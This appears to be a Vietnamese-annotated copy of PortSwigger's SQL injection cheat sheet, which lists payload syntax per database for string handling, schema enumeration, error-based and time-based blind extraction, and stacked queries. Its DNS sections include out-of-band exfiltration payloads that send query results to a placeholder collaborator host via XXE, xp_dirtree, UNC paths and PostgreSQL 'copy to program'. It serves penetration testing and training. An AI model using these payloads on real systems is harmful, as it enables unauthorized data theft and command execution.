LINK: https://portswigger.net/web-security/sql-injection/cheat-sheet 

# SQL injection cheat sheet

SQL injection cheat sheet chứa các ví dụ về cú pháp hữu ích mà bạn có thể sử dụng để thực hiện nhiều tác vụ thường gặp khi tiến hành các cuộc tấn công SQL injection.

# String concatenation (Nối chuỗi)

Bạn có thể nối nhiều chuỗi lại với nhau để tạo thành một chuỗi duy nhất.

|**Hệ quản trị CSDL**|**Cú pháp nối chuỗi (String Concatenation)**|
| :--- | :--- |
| **Oracle** | `'foo'\|\|'bar'` |
| **Microsoft** | `'foo'+'bar'` |
| **PostgreSQL** | `'foo'\|\|'bar'` hoặc `'foo' 'bar'` (có khoảng trắng) |
| **MySQL** | `CONCAT('foo','bar')` |

# Substring (cắt chuỗi con)

Bạn có thể trích xuất một phần của chuỗi, bắt đầu từ một vị trí xác định với độ dài xác định. Lưu ý rằng chỉ số offset bắt đầu từ 1. Mỗi biểu thức sau đây đều trả về chuỗi `ba`.

|**Hệ quản trị CSDL**|**Cú pháp cắt chuỗi (Substring)**|
| :--- | :--- |
|**Oracle**|`SUBSTR('foobar', 4, 2)`|
|**Microsoft**|`SUBSTRING('foobar', 4, 2)`|
|**PostgreSQL**|`SUBSTRING('foobar', 4, 2)`|
|**MySQL**|`SUBSTRING('foobar', 4, 2)`|

# Comments

Bạn có thể sử dụng comment để cắt ngắn truy vấn và loại bỏ phần còn lại của truy vấn gốc (phía sau dữ liệu đầu vào của bạn).

|**Hệ quản trị CSDL**|**Cú pháp comment**|
| :--- | :--- |
|**Oracle**|`--comment`|
|**Microsoft**|`--comment` (1 dòng) và `/*comment*/` (nhiều dòng)|
|**PostgreSQL**|`--comment` (1 dòng) và `/*comment*/` (nhiều dòng)|
|**MySQL**|`--comment`hoặc `#comment` (1 dòng) và `/*comment*/` (nhiều dòng)|

# Database version

Bạn có thể truy vấn cơ sở dữ liệu để xác định loại và phiên bản của nó. Thông tin này rất hữu ích khi xây dựng các cuộc tấn công phức tạp hơn.

|**Hệ quản trị CSDL**|**Cú pháp lấy version**|
| :--- | :--- |
|**Oracle**|`SELECT banner FROM v$version` hoặc `SELECT version FROM v$instance`|
|**Microsoft**|`SELECT @@version`|
|**PostgreSQL**|`SELECT version()`|
|**MySQL**|`SELECT @@version`|

# Database contents

Bạn có thể liệt kê các bảng tồn tại trong cơ sở dữ liệu và các cột mà những bảng đó chứa.

| **Hệ quản trị CSDL** | **Liệt kê tất cả các Bảng (Tables)** | **Liệt kê tất cả các Cột (Columns)** |
| :--- | :--- | :--- |
| **Oracle** | `SELECT * FROM all_tables` | `SELECT * FROM all_tab_columns WHERE table_name = 'TABLE-NAME-HERE'` |
| **Microsoft** | `SELECT * FROM information_schema.tables` | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| **PostgreSQL** | `SELECT * FROM information_schema.tables` | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |
| **MySQL** | `SELECT * FROM information_schema.tables` | `SELECT * FROM information_schema.columns WHERE table_name = 'TABLE-NAME-HERE'` |


# Conditional errors

Bạn có thể kiểm tra một điều kiện boolean duy nhất và kích hoạt lỗi cơ sở dữ liệu nếu điều kiện đó là đúng.

| Hệ quản trị CSDL | Cú pháp ép lỗi (Conditional Error) |
| :--- | :--- |
| **Oracle** | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN TO_CHAR(1/0) ELSE NULL END FROM dual` |
| **Microsoft** | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/0 ELSE NULL END` |
| **PostgreSQL** | `1 = (SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 1/(SELECT 0) ELSE NULL END)` |
| **MySQL** | `SELECT IF(YOUR-CONDITION-HERE,(SELECT table_name FROM information_schema.tables),'a')` |

# Trích xuất dữ liệu thông qua thông báo lỗi hiển thị (Extracting data via visible error messages)

Bạn có thể kích hoạt các thông báo lỗi làm rò rỉ dữ liệu nhạy cảm được trả về bởi truy vấn độc hại của mình.

| **Hệ quản trị CSDL** | **Cú pháp trích xuất dữ liệu qua thông báo lỗi (Error-based)** | **Ví dụ thông báo lỗi trả về** |
| :--- | :--- | :--- |
| **Microsoft** | `SELECT 'foo' WHERE 1 = (SELECT 'secret')` | `Conversion failed when converting the varchar value 'secret' to data type int.` |
| **PostgreSQL** | `SELECT CAST((SELECT password FROM users LIMIT 1) AS int)` | `invalid input syntax for integer: "secret"` |
| **MySQL** | `SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))` | `XPATH syntax error: '\secret'` |

# Batched (or stacked) queries

Bạn có thể sử dụng truy vấn theo lô để thực thi nhiều truy vấn liên tiếp. Lưu ý rằng mặc dù các truy vấn phía sau vẫn được thực thi, nhưng kết quả của chúng không được trả về cho ứng dụng. Do đó, kỹ thuật này chủ yếu hữu ích đối với các lỗ hổng blind SQL injection, nơi bạn có thể dùng truy vấn thứ hai để kích hoạt truy vấn DNS, lỗi có điều kiện hoặc độ trễ thời gian.

| **Hệ quản trị CSDL** | **Cú pháp truy vấn gộp (Batched Queries)** |
| :--- | :--- |
| **Oracle** | Không hỗ trợ truy vấn gộp (Does not support batched queries). |
| **Microsoft** | `QUERY-1-HERE; QUERY-2-HERE` hoặc `QUERY-1-HERE QUERY-2-HERE` |
| **PostgreSQL** | `QUERY-1-HERE; QUERY-2-HERE` |
| **MySQL** | `QUERY-1-HERE; QUERY-2-HERE` |

>Note
Với MySQL, truy vấn gộp thường không thể dùng cho SQL injection. Tuy nhiên, đôi khi điều này vẫn khả thi nếu ứng dụng mục tiêu sử dụng một số API PHP hoặc Python nhất định để giao tiếp với cơ sở dữ liệu MySQL.

# Time delays

Bạn có thể gây ra độ trễ thời gian trong cơ sở dữ liệu khi truy vấn được xử lý. Các ví dụ sau sẽ tạo ra độ trễ vô điều kiện 10 giây.

| **Hệ quản trị CSDL** | **Cú pháp gây trễ thời gian (Time Delay)** |
| :--- | :--- |
| **Oracle** | `dbms_pipe.receive_message(('a'),10)` |
| **Microsoft** | `WAITFOR DELAY '0:0:10'` |
| **PostgreSQL** | `SELECT pg_sleep(10)` |
| **MySQL** | `SELECT SLEEP(10)` |

# Conditional time delays

Bạn có thể kiểm tra một điều kiện boolean duy nhất và kích hoạt độ trễ thời gian nếu điều kiện đó là đúng.

| **Hệ quản trị CSDL** | **Cú pháp gây trễ có điều kiện (Conditional Time Delay)** |
| :--- | :--- |
| **Oracle** | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN 'a'\|\|dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual` |
| **Microsoft** | `IF (YOUR-CONDITION-HERE) WAITFOR DELAY '0:0:10'` |
| **PostgreSQL** | `SELECT CASE WHEN (YOUR-CONDITION-HERE) THEN pg_sleep(10) ELSE pg_sleep(0) END` |
| **MySQL** | `SELECT IF(YOUR-CONDITION-HERE,SLEEP(10),'a')` |

# DNS lookup

Bạn có thể buộc cơ sở dữ liệu thực hiện một truy vấn DNS tới một domain bên ngoài. Để làm điều này, bạn cần sử dụng Burp Collaborator để tạo một subdomain Burp Collaborator duy nhất dùng trong cuộc tấn công, sau đó kiểm tra (poll) máy chủ Collaborator để xác nhận rằng truy vấn DNS đã xảy ra.

| **Hệ quản trị CSDL** | **Cú pháp kích hoạt DNS Lookup (OAST)** | **Ghi chú**|
| :--- | :--- | :--- |
| **Oracle** | `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual` | Tận dụng lỗi XXE để kích hoạt truy vấn DNS. Lỗ hổng này đã được vá, nhưng hiện vẫn còn rất nhiều hệ thống Oracle chưa được vá. |
| **Oracle (Patched)** | `SELECT UTL_INADDR.get_host_address('BURP-COLLABORATOR-SUBDOMAIN')` | Kỹ thuật này hoạt động trên các hệ thống Oracle đã được vá đầy đủ, nhưng yêu cầu quyền cao (**Elevated Privileges**). |
| **Microsoft** | `exec master..xp_dirtree '//BURP-COLLABORATOR-SUBDOMAIN/a'` | Sử dụng thủ tục hệ thống để quét cây thư mục qua đường dẫn mạng. |
| **PostgreSQL** | `copy (SELECT '') to program 'nslookup BURP-COLLABORATOR-SUBDOMAIN'` | Thực thi lệnh `nslookup` thông qua quyền của user database. |
| **MySQL (Windows)** | `LOAD_FILE('\\\\\\\\BURP-COLLABORATOR-SUBDOMAIN\\\\a')` hoặc `SELECT ... INTO OUTFILE '\\\\\\\\BURP-COLLABORATOR-SUBDOMAIN\a'` | Chỉ hoạt động trên môi trường **Windows** (truy cập đường dẫn UNC). |

# Truy vấn DNS kèm theo trích xuất dữ liệu (DNS lookup with data exfiltration)

Bạn có thể buộc cơ sở dữ liệu thực hiện truy vấn DNS tới một domain bên ngoài có chứa kết quả của truy vấn được chèn vào. Để làm điều này, bạn cần sử dụng Burp Collaborator để tạo một subdomain Burp Collaborator duy nhất, sau đó kiểm tra máy chủ Collaborator để lấy chi tiết của các tương tác DNS, bao gồm cả dữ liệu đã bị exfiltrate.

| **Hệ quản trị CSDL** | **Cú pháp trích xuất dữ liệu qua DNS (OAST Exfiltration)** | **Ghi chú** |
| :--- | :--- | :--- |
| **Oracle** | `SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'\|\|(SELECT YOUR-QUERY-HERE)\|\|'.BURP-COLLABORATOR-SUBDOMAIN/"> %remote;]>'),'/l') FROM dual` | Nối kết quả truy vấn vào subdomain để gửi ra ngoài qua XXE. |
| **Microsoft** | `declare @p varchar(1024);set @p=(SELECT YOUR-QUERY-HERE);exec('master..xp_dirtree "//'+@p+'.BURP-COLLABORATOR-SUBDOMAIN/a"')` | Khai báo biến, gán kết quả truy vấn và kích hoạt UNC path. |
| **PostgreSQL** | `CREATE OR REPLACE FUNCTION f() RETURNS void AS $$DECLARE c text; DECLARE p text; BEGIN SELECT INTO p (SELECT YOUR-QUERY-HERE); c := 'copy (SELECT '''') to program ''nslookup '\|\|p\|\|'.BURP-COLLABORATOR-SUBDOMAIN'''; EXECUTE c; END;$$ LANGUAGE plpgsql SECURITY DEFINER; SELECT f();` | Tạo hàm để thực thi lệnh `nslookup` kèm theo dữ liệu cần trích xuất. |
| **MySQL (Windows)** | `SELECT YOUR-QUERY-HERE INTO OUTFILE '\\\\\\\\BURP-COLLABORATOR-SUBDOMAIN\\a'` | Ghi kết quả truy vấn trực tiếp vào một đường dẫn mạng (UNC path). |

![image](https://hackmd.io/_uploads/rkGMYnOwWl.png)
![image](https://hackmd.io/_uploads/rJbLFhuPWl.png)
![image](https://hackmd.io/_uploads/ByaRt2_vWg.png)
![image](https://hackmd.io/_uploads/rJryih_P-g.png)
![image](https://hackmd.io/_uploads/HJSXoh_PZx.png)
![image](https://hackmd.io/_uploads/SJHrj3uv-g.png)
